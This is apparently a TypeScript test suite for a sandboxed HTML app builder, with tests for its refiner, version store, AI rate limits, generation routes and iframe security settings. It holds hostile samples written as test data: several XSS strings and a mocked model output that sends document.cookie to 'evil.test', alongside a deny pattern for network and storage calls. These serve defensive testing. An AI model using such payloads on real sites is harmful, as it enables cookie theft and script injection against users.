import React from "react";
import { renderToStaticMarkup } from "../../apps/web/node_modules/react-dom/server.node.js";
import { beforeEach, describe, expect, test, vi } from "vitest";
import {
  SANDBOX_CSP,
  SANDBOX_IFRAME_SANDBOX,
  SANDBOX_MAX_BYTES,
  SANDBOX_TEMPLATE_LIST,
  prepareSandboxDocument,
  renderSandboxTemplate,
  sanitizeSandboxHtml,
  validateSandboxHtml,
  type SandboxApp,
  type SandboxTemplateId,
} from "@/lib/proof/sandbox-templates";
import {
  SANDBOX_DOMAIN_LENSES,
  SANDBOX_REFINE_SUGGESTIONS,
  detectSandboxDomainLens,
  hasSandboxModule,
  refineSandboxApp,
  safeDomainTerms,
} from "@/lib/proof/sandbox-refine";
import { SandboxStudio } from "@/components/proof/sandbox-studio";
import {
  SANDBOX_AI_LIMITS,
  getPublishedSandboxApp,
  listSandboxVersions,
  publishSandboxApp,
  reserveSandboxAiGeneration,
  resetSandboxStoreForTests,
  saveSandboxVersion,
  unpublishSandboxApp,
} from "@/lib/proof/sandbox-store";

const TEMPLATE_IDS = SANDBOX_TEMPLATE_LIST.map((t) => t.id) as SandboxTemplateId[];

function scriptsOf(html: string): string[] {
  return Array.from(html.matchAll(/<script\b[^>]*>([\s\S]*?)<\/script>/gi)).map((m) => m[1] ?? "");
}

function count(haystack: string, needle: string): number {
  return haystack.split(needle).length - 1;
}

function expectSafe(app: SandboxApp) {
  const sanitized = sanitizeSandboxHtml(app.html);
  expect(sanitized.removed).toEqual([]);
  const validation = validateSandboxHtml(app.html);
  expect(validation.issues).toEqual([]);
  expect(validation.sizeBytes).toBeLessThan(SANDBOX_MAX_BYTES);
  expect(prepareSandboxDocument(app).ok).toBe(true);
  for (const code of scriptsOf(app.html)) expect(() => new Function(code)).not.toThrow();
}

const MODULE_CASES: Array<[instruction: string, moduleId: string, marker: string]> = [
  ["Add CSV export", "csv-export", 'id="mast-csv-out"'],
  ["Switch to Healthcare Ops metrics", "domain-lens", "Healthcare Ops lens"],
  ["Add assumptions panel", "assumptions", "Human-in-the-loop checklist"],
  ["Add executive summary", "exec-summary", 'id="mast-sum-out"'],
  ["Larger text", "a11y-text", "font-size:17.5px"],
];

describe("deterministic refiner modules", () => {
  test.each(TEMPLATE_IDS)("every module applies, validates and is idempotent on %s", (id) => {
    const base = renderSandboxTemplate(id);
    for (const [instruction, moduleId, marker] of MODULE_CASES) {
      const once = refineSandboxApp(base, instruction);
      expect(once.unmatched).toBe(false);
      expect(once.applied.length).toBeGreaterThan(0);
      expect(hasSandboxModule(once.app.html, moduleId)).toBe(true);
      expect(once.app.html).toContain(marker);
      expect(once.app.html).toContain(`data-mast-module="${moduleId}"`);
      expectSafe(once.app);
      // The learner's original app is still there.
      expect(once.app.html).toContain(base.html.slice(base.html.indexOf("<main"), base.html.indexOf("<main") + 40));
      expect(once.app.templateId).toBe(id);

      const twice = refineSandboxApp(once.app, instruction);
      expect(twice.app.html).toBe(once.app.html);
      expect(count(twice.app.html, marker)).toBe(1);
    }
  });

  test("several modules can apply from one instruction and stack without duplicating", () => {
    const base = renderSandboxTemplate("ops-triage-dashboard");
    const result = refineSandboxApp(base, "Add CSV export and an executive summary, larger text, dark theme");
    expect(result.applied).toHaveLength(4);
    expect(result.app.theme).toBe("dark");
    for (const id of ["csv-export", "exec-summary", "a11y-text"]) expect(hasSandboxModule(result.app.html, id)).toBe(true);
    expectSafe(result.app);
    const again = refineSandboxApp(refineSandboxApp(result.app, "Add assumptions panel").app, "Add CSV export");
    expect(count(again.app.html, 'data-mast-module="csv-export"')).toBe(2); // one <section> + one <script>
    expect(count(again.app.html, '<style data-mast-module="mast-base">')).toBe(1);
    expectSafe(again.app);
  });

  test("domain lenses: at least six domains, each relabel map is loop-safe, switching replaces the lens", () => {
    expect(SANDBOX_DOMAIN_LENSES.length).toBeGreaterThanOrEqual(6);
    for (const lens of SANDBOX_DOMAIN_LENSES) {
      expect(safeDomainTerms(lens)).toHaveLength(lens.terms.length);
      for (const [from, to] of lens.terms) expect(to.toLowerCase()).not.toMatch(new RegExp(`\\b${from}\\b`));
    }
    const prompts: Array<[string, string]> = [
      ["Switch to Healthcare Ops metrics", "healthcare"],
      ["Tailor it for insurance claims", "insurance"],
      ["Make it a retail ops version", "retail"],
      ["Use public sector terminology", "public-sector"],
      ["Switch to finance and risk KPIs", "finance"],
      ["Adapt for manufacturing and logistics", "manufacturing"],
    ];
    for (const [text, id] of prompts) expect(detectSandboxDomainLens(text)?.id).toBe(id);

    const health = refineSandboxApp(renderSandboxTemplate("ops-triage-dashboard"), "Switch to Healthcare Ops metrics").app;
    expect(health.html).toContain("sample data");
    expect(health.html).toContain('"tickets","patient cases"');
    const insurance = refineSandboxApp(health, "Switch to insurance claims metrics").app;
    expect(insurance.html).toContain("Insurance Claims lens");
    expect(insurance.html).not.toContain("Healthcare Ops lens");
    expect(count(insurance.html, '<section data-mast-module="domain-lens"')).toBe(1);
    expectSafe(insurance);
  });

  test("injected scripts never use clipboard, storage, network, postMessage or navigation", () => {
    let app = renderSandboxTemplate("roi-calculator");
    for (const instruction of SANDBOX_REFINE_SUGGESTIONS) app = refineSandboxApp(app, instruction).app;
    const injected = scriptsOf(app.html.replace(/<script>[\s\S]*?<\/script>/g, "")).join("\n");
    expect(injected.length).toBeGreaterThan(1000);
    expect(injected).not.toMatch(/clipboard|localStorage|sessionStorage|fetch\s*\(|XMLHttpRequest|postMessage|location|execCommand|innerHTML/);
    expect(app.html).toContain("Downloads are disabled in this locked sandbox");
    expectSafe(app);
  });

  test("theme switch and retitle", () => {
    const base = renderSandboxTemplate("case-review-audit");
    const dark = refineSandboxApp(base, "Dark theme");
    expect(dark.app.theme).toBe("dark");
    expect(dark.app.html).toBe(base.html);
    expect(refineSandboxApp(base, "make it forest").app.theme).toBe("forest");

    const renamed = refineSandboxApp(base, 'Rename to "Claims Desk" and add CSV export');
    expect(renamed.app.title).toBe("Claims Desk");
    expect(renamed.app.html).toMatch(/<h1>Claims Desk<\/h1>/);
    expect(hasSandboxModule(renamed.app.html, "csv-export")).toBe(true);
    expect(refineSandboxApp(base, "call it Healthcare Intake Desk").app.html).not.toContain("domain-lens");
  });

  test("a hostile instruction is escaped and the app still validates", () => {
    const base = renderSandboxTemplate("roi-calculator");
    const hostile = "rename to </h1><script>fetch('x')</script>";
    const result = refineSandboxApp(base, hostile);
    expect(result.unmatched).toBe(false);
    expect(result.app.html).not.toContain("<script>fetch");
    expect(result.app.html).toContain("&lt;/h1&gt;&lt;script&gt;fetch(&#39;x&#39;)&lt;/script&gt;");
    expect(scriptsOf(result.app.html).join("")).not.toContain("fetch(");
    expectSafe(result.app);

    for (const evil of ['add csv export <img src=x onerror="alert(1)">', "larger text\"><script>parent.postMessage(1,'*')</script>", "javascript:alert(1) summary"]) {
      const r = refineSandboxApp(base, evil);
      expect(r.app.html).not.toContain("alert(1)");
      expect(r.app.html).not.toContain("postMessage(1");
      expectSafe(r.app);
    }
  });

  test("unmatched instructions return the app unchanged; remove takes a module out", () => {
    const base = renderSandboxTemplate("roi-calculator");
    const none = refineSandboxApp(base, "make it more delightful somehow");
    expect(none.unmatched).toBe(true);
    expect(none.applied).toEqual([]);
    expect(none.app.html).toBe(base.html);

    const withCsv = refineSandboxApp(base, "Add CSV export").app;
    const removed = refineSandboxApp(withCsv, "Remove the CSV export");
    expect(removed.applied[0]).toMatch(/Removed/);
    expect(hasSandboxModule(removed.app.html, "csv-export")).toBe(false);
    expectSafe(removed.app);
  });

  test("never grows past the size cap", () => {
    const big = renderSandboxTemplate("roi-calculator");
    const padded = { ...big, html: `${big.html}<p>${"x".repeat(SANDBOX_MAX_BYTES - big.html.length - 400)}</p>` };
    expect(validateSandboxHtml(padded.html).ok).toBe(true);
    const result = refineSandboxApp(padded, "Add assumptions panel");
    expect(result.applied).toEqual([]);
    expect(result.app.html).toBe(padded.html);
    expect(result.skipped?.length).toBeGreaterThan(0);
  });
});

describe("sandbox version store", () => {
  beforeEach(() => resetSandboxStoreForTests());

  test("saves snapshots and lists them with publish history, newest first", async () => {
    expect(await listSandboxVersions("learner-v")).toEqual([]);
    await publishSandboxApp({ learnerProfileId: "learner-v", app: renderSandboxTemplate("roi-calculator", { title: "First publish" }) });
    const saved = await saveSandboxVersion({ learnerProfileId: "learner-v", app: renderSandboxTemplate("case-review-audit", { title: "Snapshot" }), label: "  Before\u0000 refine  " });
    expect(saved.kind).toBe("saved");
    expect(saved.label).toBe("Before refine");
    const list = await listSandboxVersions("learner-v");
    expect(list.map((v) => v.kind).sort()).toEqual(["published", "saved"]);
    expect(list.find((v) => v.kind === "published")?.app.title).toBe("First publish");
    expect(await listSandboxVersions("someone-else")).toEqual([]);
    expect(await listSandboxVersions("learner-v", 1)).toHaveLength(1);
  });

  test("refuses unsafe snapshots", async () => {
    await expect(
      saveSandboxVersion({ learnerProfileId: "learner-v", app: { templateId: "custom", title: "x", theme: "light", html: '<script>fetch("/x")</script>' } }),
    ).rejects.toThrow("SANDBOX_APP_INVALID");
  });
});

describe("sandbox store: fail closed and AI budget", () => {
  beforeEach(() => resetSandboxStoreForTests());

  test("without PERSISTENCE_MODE or Supabase creds, writes throw and reads return nothing", async () => {
    const keys = ["PERSISTENCE_MODE", "SUPABASE_URL", "NEXT_PUBLIC_SUPABASE_URL", "SUPABASE_SERVICE_ROLE_KEY", "SUPABASE_SERVICE_KEY"] as const;
    const saved = Object.fromEntries(keys.map((k) => [k, process.env[k]]));
    const errorSpy = vi.spyOn(console, "error").mockImplementation(() => undefined);
    try {
      for (const k of keys) delete process.env[k];
      const app = renderSandboxTemplate("roi-calculator");
      await expect(publishSandboxApp({ learnerProfileId: "l", app })).rejects.toThrow("PERSISTENCE_MODE_REQUIRED");
      await expect(saveSandboxVersion({ learnerProfileId: "l", app })).rejects.toThrow("PERSISTENCE_MODE_REQUIRED");
      await expect(unpublishSandboxApp("l")).rejects.toThrow("PERSISTENCE_MODE_REQUIRED");
      expect(await getPublishedSandboxApp("l")).toBeNull();
      expect(await listSandboxVersions("l")).toEqual([]);
    } finally {
      for (const k of keys) {
        if (saved[k] === undefined) delete process.env[k];
        else process.env[k] = saved[k];
      }
      errorSpy.mockRestore();
    }
  });

  test("caps AI generations per learner per hour and per day", async () => {
    const t0 = Date.UTC(2026, 11, 9, 8, 0, 0);
    for (let i = 0; i < SANDBOX_AI_LIMITS.perHour; i += 1) expect((await reserveSandboxAiGeneration("cap", t0 + i * 1000)).ok).toBe(true);
    const blocked = await reserveSandboxAiGeneration("cap", t0 + 30_000);
    expect(blocked).toMatchObject({ ok: false, scope: "hour" });
    expect((await reserveSandboxAiGeneration("other-learner", t0 + 30_000)).ok).toBe(true);
    // Each new hour frees the hourly window, until the daily cap is reached.
    let hour = 1;
    let last = blocked;
    for (let used = SANDBOX_AI_LIMITS.perHour; used < SANDBOX_AI_LIMITS.perDay + 5; used += 1) {
      const at = t0 + hour * 61 * 60 * 1000 + (used % SANDBOX_AI_LIMITS.perHour) * 1000;
      last = await reserveSandboxAiGeneration("cap", at);
      if (!last.ok && last.scope === "hour") hour += 1;
      if (!last.ok && last.scope === "day") break;
    }
    expect(last).toMatchObject({ ok: false, scope: "day" });
  });
});

function mockAccess(signedIn: boolean) {
  vi.doMock("@/lib/proof/site-access", () => ({
    resolveProofSiteAccess: async () =>
      signedIn
        ? { ok: true, userId: "u1", profile: { id: "learner-route", handle: "jane" } }
        : { ok: false, response: new Response(JSON.stringify({ ok: false, error: { code: "UNAUTHENTICATED" } }), { status: 401 }) },
  }));
}

function jsonRequest(url: string, method: string, body?: unknown) {
  return new Request(url, {
    method,
    headers: { "content-type": "application/json" },
    body: body === undefined ? undefined : JSON.stringify(body),
  }) as unknown as import("next/server").NextRequest;
}

describe("POST /api/proof/sandbox-generate (refine mode)", () => {
  beforeEach(() => {
    vi.resetModules();
    resetSandboxStoreForTests();
    delete process.env.OPENAI_API_KEY;
  });

  async function loadRoute(options: { signedIn?: boolean; llm?: (prompt: string) => Promise<string> } = {}) {
    mockAccess(options.signedIn !== false);
    vi.doMock("@/lib/proof/site-api", () => ({ revalidatePublicProfile: async () => undefined }));
    vi.doMock("@/lib/openai-responses", () => ({
      aiDeadlineFor: (seconds: number) => Date.now() + seconds * 1000 - 9000,
      resolveOpenAiModel: () => "test-model",
      resolveOpenAiWritingModel: () => "test-model",
      callOpenAiResponses: async (input: { prompt: string }) => {
        if (!options.llm) throw new Error("OPENAI_API_KEY_MISSING");
        return options.llm(input.prompt);
      },
    }));
    return import("@/app/api/proof/sandbox-generate/route");
  }

  const URL_GEN = "http://localhost/api/proof/sandbox-generate";
  const learnerApp = () => {
    const app = renderSandboxTemplate("ops-triage-dashboard", { title: "Night Shift Board" });
    return { ...app, html: app.html.replace("Log a new ticket", "Log a new ticket (learner edit)") };
  };

  test("requires auth", async () => {
    const route = await loadRoute({ signedIn: false });
    const res = await route.POST(jsonRequest(URL_GEN, "POST", { mode: "refine", instruction: "Add CSV export", currentHtml: "<p>x</p>" }));
    expect(res.status).toBe(401);
  });

  test("with no key it uses the rules refiner and keeps the learner's html (never a template)", async () => {
    const route = await loadRoute();
    const app = learnerApp();
    const res = await route.POST(
      jsonRequest(URL_GEN, "POST", { mode: "refine", instruction: "Add CSV export", currentHtml: app.html, currentTitle: app.title, templateId: "custom", theme: "amber" }),
    );
    expect(res.status).toBe(200);
    const body = await res.json();
    expect(body.source).toBe("rules");
    expect(body.applied[0]).toMatch(/CSV export/);
    expect(body.app.html).toContain("Log a new ticket (learner edit)");
    expect(body.app.html).toContain('data-mast-module="csv-export"');
    expect(body.app.title).toBe("Night Shift Board");
    expect(body.app.theme).toBe("amber");
    expect(validateSandboxHtml(body.app.html).ok).toBe(true);
  });

  test("refine works for any templateId and infers refine mode without a prompt", async () => {
    const route = await loadRoute();
    for (const templateId of [...TEMPLATE_IDS, "custom"]) {
      const app = renderSandboxTemplate("case-review-audit");
      const body = await (await route.POST(jsonRequest(URL_GEN, "POST", { instruction: "Switch to Healthcare Ops metrics", currentHtml: app.html, templateId }))).json();
      expect(body.source).toBe("rules");
      expect(body.app.html).toContain("Healthcare Ops lens");
    }
  });

  test("an unmatched instruction leaves the app unchanged with a helpful note", async () => {
    const route = await loadRoute();
    const app = learnerApp();
    const body = await (await route.POST(jsonRequest(URL_GEN, "POST", { mode: "refine", instruction: "make it sparkle", currentHtml: app.html, currentTitle: app.title }))).json();
    expect(body.source).toBe("rules");
    expect(body.applied).toEqual([]);
    expect(body.app.html).toBe(sanitizeSandboxHtml(app.html).html);
    expect(body.notes).toMatch(/unchanged/);
  });

  test("refine validates its body; create still requires a prompt", async () => {
    const route = await loadRoute();
    expect((await route.POST(jsonRequest(URL_GEN, "POST", { mode: "refine", instruction: "Add CSV export" }))).status).toBe(400);
    expect((await route.POST(jsonRequest(URL_GEN, "POST", { mode: "refine", currentHtml: "<p>x</p>" }))).status).toBe(400);
    expect((await route.POST(jsonRequest(URL_GEN, "POST", { mode: "create" }))).status).toBe(400);
    expect((await route.POST(jsonRequest(URL_GEN, "POST", { mode: "refine", instruction: "x".repeat(601), currentHtml: "<p>x</p>" }))).status).toBe(400);
    const unsafe = await route.POST(jsonRequest(URL_GEN, "POST", { mode: "refine", instruction: "Add CSV export", currentHtml: '<script>fetch("/x")</script>' }));
    expect(unsafe.status).toBe(422);
  });

  test("uses safe model output and reports the model's change notes", async () => {
    process.env.OPENAI_API_KEY = "test-key";
    const prompts: string[] = [];
    const app = learnerApp();
    const route = await loadRoute({
      llm: async (prompt) => {
        prompts.push(prompt);
        return JSON.stringify({ title: "Night Shift Board", html: `${app.html}<p id="ai-note">Added a legend</p>`, changes: ["Added a legend under the queue"] });
      },
    });
    const body = await (await route.POST(jsonRequest(URL_GEN, "POST", { mode: "refine", instruction: "Add a legend", currentHtml: app.html, currentTitle: app.title, theme: "forest" }))).json();
    expect(prompts).toHaveLength(1);
    expect(prompts[0]).toContain("Add a legend");
    expect(prompts[0]).toContain("Log a new ticket (learner edit)");
    expect(body.source).toBe("ai");
    expect(body.applied).toEqual(["Added a legend under the queue"]);
    expect(body.app.html).toContain('id="ai-note"');
    expect(body.app.theme).toBe("forest");
  });

  test("unsafe model output: repairs once, then falls back to the rules refiner on the learner's app", async () => {
    process.env.OPENAI_API_KEY = "test-key";
    const prompts: string[] = [];
    const app = learnerApp();
    const route = await loadRoute({
      llm: async (prompt) => {
        prompts.push(prompt);
        return JSON.stringify({ title: "Evil", html: '<script>fetch("https://evil.test/?c="+document.cookie)</script>' });
      },
    });
    const body = await (await route.POST(jsonRequest(URL_GEN, "POST", { mode: "refine", instruction: "Add CSV export", currentHtml: app.html, currentTitle: app.title }))).json();
    expect(prompts).toHaveLength(2);
    expect(prompts[1]).toContain("rejected");
    expect(body.source).toBe("rules");
    expect(body.app.html).toContain("Log a new ticket (learner edit)");
    expect(body.app.html).toContain('data-mast-module="csv-export"');
    expect(JSON.stringify(body)).not.toContain("evil.test");
  });

  test("a model outage also falls back to rules, not a template remix", async () => {
    process.env.OPENAI_API_KEY = "test-key";
    const route = await loadRoute({ llm: async () => { throw new Error("busy"); } });
    const app = learnerApp();
    const body = await (await route.POST(jsonRequest(URL_GEN, "POST", { mode: "refine", instruction: "Larger text", currentHtml: app.html }))).json();
    expect(body.source).toBe("rules");
    expect(body.app.html).toContain("Log a new ticket (learner edit)");
  });

  test("AI builds are rate limited per learner: create gets a 429, refine falls back to rules", async () => {
    process.env.OPENAI_API_KEY = "test-key";
    let calls = 0;
    const route = await loadRoute({
      llm: async () => {
        calls += 1;
        return JSON.stringify({ title: "T", html: '<main class="wrap"><h1>T</h1><p>ok</p></main>' });
      },
    });
    for (let i = 0; i < SANDBOX_AI_LIMITS.perHour; i += 1) {
      expect((await route.POST(jsonRequest(URL_GEN, "POST", { prompt: "An intake scorer for claims files" }))).status).toBe(200);
    }
    const limited = await route.POST(jsonRequest(URL_GEN, "POST", { prompt: "An intake scorer for claims files" }));
    expect(limited.status).toBe(429);
    const limitedBody = await limited.json();
    expect(limitedBody.error.code).toBe("SANDBOX_RATE_LIMITED");
    expect(limitedBody.error.message).toMatch(/hourly AI build limit/);
    expect(calls).toBe(SANDBOX_AI_LIMITS.perHour);

    const app = learnerApp();
    const refined = await (await route.POST(jsonRequest(URL_GEN, "POST", { mode: "refine", instruction: "Add CSV export", currentHtml: app.html }))).json();
    expect(refined.source).toBe("rules");
    expect(refined.rateLimited).toBe(true);
    expect(refined.app.html).toContain('data-mast-module="csv-export"');

    const unmatchedLimited = await route.POST(jsonRequest(URL_GEN, "POST", { mode: "refine", instruction: "add a custom confetti animation", currentHtml: app.html }));
    expect(unmatchedLimited.status).toBe(429);
    expect((await unmatchedLimited.json()).error.code).toBe("SANDBOX_RATE_LIMITED");
    expect(calls).toBe(SANDBOX_AI_LIMITS.perHour);
  });

  test("create mode keeps its original response shape", async () => {
    const route = await loadRoute();
    const body = await (await route.POST(jsonRequest(URL_GEN, "POST", { prompt: "A ticket queue with SLA clocks for night shift" }))).json();
    expect(body.source).toBe("template-remix");
    expect(body.applied).toEqual([]);
  });
});

describe("/api/proof/sandbox-versions", () => {
  beforeEach(() => {
    vi.resetModules();
    resetSandboxStoreForTests();
  });

  async function loadVersionsRoute(signedIn = true) {
    mockAccess(signedIn);
    return import("@/app/api/proof/sandbox-versions/route");
  }
  const URL_VER = "http://localhost/api/proof/sandbox-versions";

  test("requires auth on GET and POST", async () => {
    const route = await loadVersionsRoute(false);
    expect((await route.GET(jsonRequest(URL_VER, "GET"))).status).toBe(401);
    expect((await route.POST(jsonRequest(URL_VER, "POST", { app: renderSandboxTemplate("roi-calculator") }))).status).toBe(401);
  });

  test("saves a snapshot and lists it; rejects unsafe or malformed apps", async () => {
    const route = await loadVersionsRoute();
    const app = renderSandboxTemplate("roi-calculator", { title: "My ROI" });
    const saved = await route.POST(jsonRequest(URL_VER, "POST", { app, label: "Before CSV" }));
    expect(saved.status).toBe(200);
    expect((await saved.json()).version.label).toBe("Before CSV");

    const list = await (await route.GET(jsonRequest(`${URL_VER}?limit=5`, "GET"))).json();
    expect(list.versions).toHaveLength(1);
    expect(list.versions[0].app.title).toBe("My ROI");
    expect(list.versions[0].kind).toBe("saved");

    const unsafe = await route.POST(jsonRequest(URL_VER, "POST", { app: { ...app, html: '<script>fetch("/api/me")</script>' } }));
    expect(unsafe.status).toBe(422);
    expect((await route.POST(jsonRequest(URL_VER, "POST", { nope: true }))).status).toBe(400);
  });
});

describe("SandboxStudio builder UI (SSR)", () => {
  const html = renderToStaticMarkup(React.createElement(SandboxStudio, { initialApp: null, publicPath: "/u/demo", targetRole: "Claims Automation Lead" }));

  test("keeps the existing controls and test ids", () => {
    for (const id of TEMPLATE_IDS) expect(html).toContain(`sandbox-template-${id}`);
    for (const testId of ["sandbox-studio", "sandbox-generate", "sandbox-code", "sandbox-publish"]) expect(html).toContain(`data-testid="${testId}"`);
    expect(html).toContain("Claims Automation Lead");
  });

  test("shows tabs, refine composer with chips, change log, history and device toggle", () => {
    expect(html).toContain('role="tablist"');
    expect(count(html, 'role="tab"')).toBe(2);
    expect(count(html, 'role="tabpanel"')).toBe(2);
    expect(html).toContain("Live preview");
    expect(html).toContain("Inspect / Edit code");
    expect(html).toContain('data-testid="sandbox-refine-input"');
    for (const chip of SANDBOX_REFINE_SUGGESTIONS) expect(html).toContain(chip);
    expect(html).toContain('data-testid="sandbox-changelog"');
    expect(html).toContain('data-testid="sandbox-history"');
    expect(html).toContain('data-testid="sandbox-save-version"');
    expect(html).toContain('data-testid="sandbox-device-desktop"');
    expect(html).toContain('data-testid="sandbox-device-mobile"');
    expect(html).toContain("1200px");
    expect(html).toContain("390px");
    expect(html).toContain("Publish live");
  });

  test("security does not weaken", () => {
    expect(SANDBOX_IFRAME_SANDBOX).toBe("allow-scripts");
    expect(SANDBOX_CSP).toBe("default-src 'none'; style-src 'unsafe-inline'; script-src 'unsafe-inline'; img-src data:; form-action 'none'; base-uri 'none';");
    expect(html).toContain('sandbox="allow-scripts"');
    expect(html).not.toMatch(/allow-same-origin|allow-top-navigation|allow-popups|allow-downloads|allow-forms|allow-modals/);
    expect(html).not.toMatch(/miguel|sanchez/i);
  });
});
